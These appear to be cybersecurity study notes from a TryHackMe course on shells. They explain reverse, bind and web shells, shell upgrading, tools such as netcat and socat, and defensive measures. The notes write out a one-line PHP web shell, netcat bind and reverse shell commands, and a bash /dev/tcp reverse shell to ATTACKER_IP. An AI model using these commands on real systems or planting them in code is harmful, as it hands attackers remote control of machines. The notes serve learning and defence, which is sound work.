# Shells Overview — THM Cyber Security 101

A **shell** is a program that provides an interface between the user and the operating system — your translator for talking to the machine. It lets you execute commands, run scripts, and control the system.

In cybersecurity, **getting a shell = gaining remote control over a target**. It is one of the primary objectives of an attack. Once a shell is obtained, an attacker can explore the system, escalate privileges, pivot to other machines, and maintain persistence.

> **Without a shell, remote hacking is almost impossible.**

---

## Types of Shells

### By Interaction Mode

| Type | Description | Example |
|------|-------------|---------|
| **Interactive** | User types commands, sees output immediately | Typing `ls` in a terminal |
| **Non-Interactive** | Runs scripts/commands without user input | A cron job executing a script |

### By Common Shell Programs

| Shell | Key Facts |
|-------|-----------|
| `bash` | Linux/Unix default — flexible and powerful |
| `sh` | Older, simpler — found on legacy systems |
| `zsh` | Like Bash but with better autocompletion and features |
| `cmd.exe` | Windows Command Prompt |
| `PowerShell` | Windows power tool — deep system access, scripting, automation |

---

## Reverse Shell vs Bind Shell

These are the two primary shell types used in attacks:

| | Reverse Shell | Bind Shell |
|--|--------------|-----------|
| **Who connects?** | Victim connects back to attacker | Attacker connects to victim |
| **Firewall-friendly?** | Yes — outbound connections are usually allowed | Harder — incoming connections are often blocked |
| **Common use** | Real-world attacks (stealthier) | CTFs and simple lab setups |
| **Requires** | Attacker sets up a listener first | Victim opens a port and waits |

> **Memory hook:**
> - **Reverse** = Victim calls you back
> - **Bind** = Victim waits for you to call

---

## Web Shells

A **web shell** is a small malicious script (PHP, ASP, JSP, etc.) uploaded to a compromised web server. It gives the attacker browser-based command execution — a backdoor through the web interface.

**Classic example — minimal PHP web shell:**
```php
<?php system($_GET['cmd']); ?>
```

Visiting `http://target.com/shell.php?cmd=whoami` executes `whoami` on the server. Even this tiny script is extremely dangerous.

**Known web shells:** `c99.php`, `r57.php`

---

## Shell Access Quality: TTY vs Pseudo-Shell

Not all shells are equal. The first shell you catch is often basic and unstable:

- No `Ctrl+C` support (kills your own listener instead)
- No tab-autocompletion
- Broken interactive commands (e.g., `su`, `ssh`, `nano`)
- No proper terminal size

A **full TTY** (Teletype Terminal) session gives true interactivity and is required for stable privilege escalation work.

---

## Shell Upgrade Techniques

Always upgrade a basic shell as soon as you catch one.

**Step 1 — Spawn a PTY with Python:**
```bash
python -c 'import pty; pty.spawn("/bin/bash")'
# or Python3:
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

**Step 2 — Fix the terminal environment:**
```bash
export TERM=xterm
```

**Alternative — use Socat** for a fully interactive shell from the start (more stable than Netcat).

---

## Common Tools

| Tool | Purpose |
|------|---------|
| **Netcat (`nc`)** | Create listeners; send/receive reverse shells; basic networking swiss-army knife |
| **Socat** | More robust than Netcat; supports encrypted connections and full TTY shells |
| **MSFvenom / Metasploit** | Craft and deliver shell payloads; automate exploitation |

---

## Shell Command Examples

### Netcat — Bind Shell (on victim)
```bash
nc -lvnp 4444 -e /bin/bash
```
Victim listens on port 4444; attacker connects to it.

### Netcat — Reverse Shell (from victim)
```bash
nc ATTACKER_IP 4444 -e /bin/bash
```
Victim calls back to attacker's listener.

### Bash — Reverse Shell One-Liner
```bash
bash -i >& /dev/tcp/ATTACKER_IP/ATTACKER_PORT 0>&1
```
- `-i` makes bash interactive
- `/dev/tcp` opens a TCP connection to the attacker
- `>&` and `0>&1` redirect stdin/stdout/stderr through that connection

---

## Why Attackers Want Shells

- **Remote command execution** on the target
- **Upload/download files**
- **Privilege escalation** — move from low-privilege user to root/admin
- **Lateral movement** — pivot to other systems inside the network
- **Persistence** — maintain access even after reboots

---

## Defender's Perspective

- **Monitor** for unusual outbound connections (reverse shells)
- **Restrict outbound traffic** — not all ports/IPs should be reachable from servers
- **Use firewalls and IDS/IPS** to detect shell-like traffic patterns
- **Patch vulnerabilities** — shells are the result of a successful exploit; fix the entry point
- **Audit file uploads** — prevent web shells by validating and restricting uploaded file types

---

## Full Summary Table

| Shell Type | Who Connects | Firewall Bypass | Common Use | Setup |
|------------|-------------|-----------------|------------|-------|
| Reverse Shell | Victim → Attacker | Yes (outbound) | Real-world attacks | Attacker runs listener |
| Bind Shell | Attacker → Victim | No (blocked inbound) | CTFs, labs | Victim opens port |
| Web Shell | Browser → Server | N/A | Website backdoors | Upload malicious script |

---

## Key Memorisers

- **Shell = your foothold** — the starting point for everything that follows
- **Reverse shells are more common** in real attacks because they bypass firewalls
- **Always upgrade** your shell to a full TTY before doing anything complex
- **Netcat is basic, Socat is better** for stability and encryption
- **Even one line of PHP** can be a fully functional web shell — never allow untrusted file uploads

---
_@kayShahbaaz_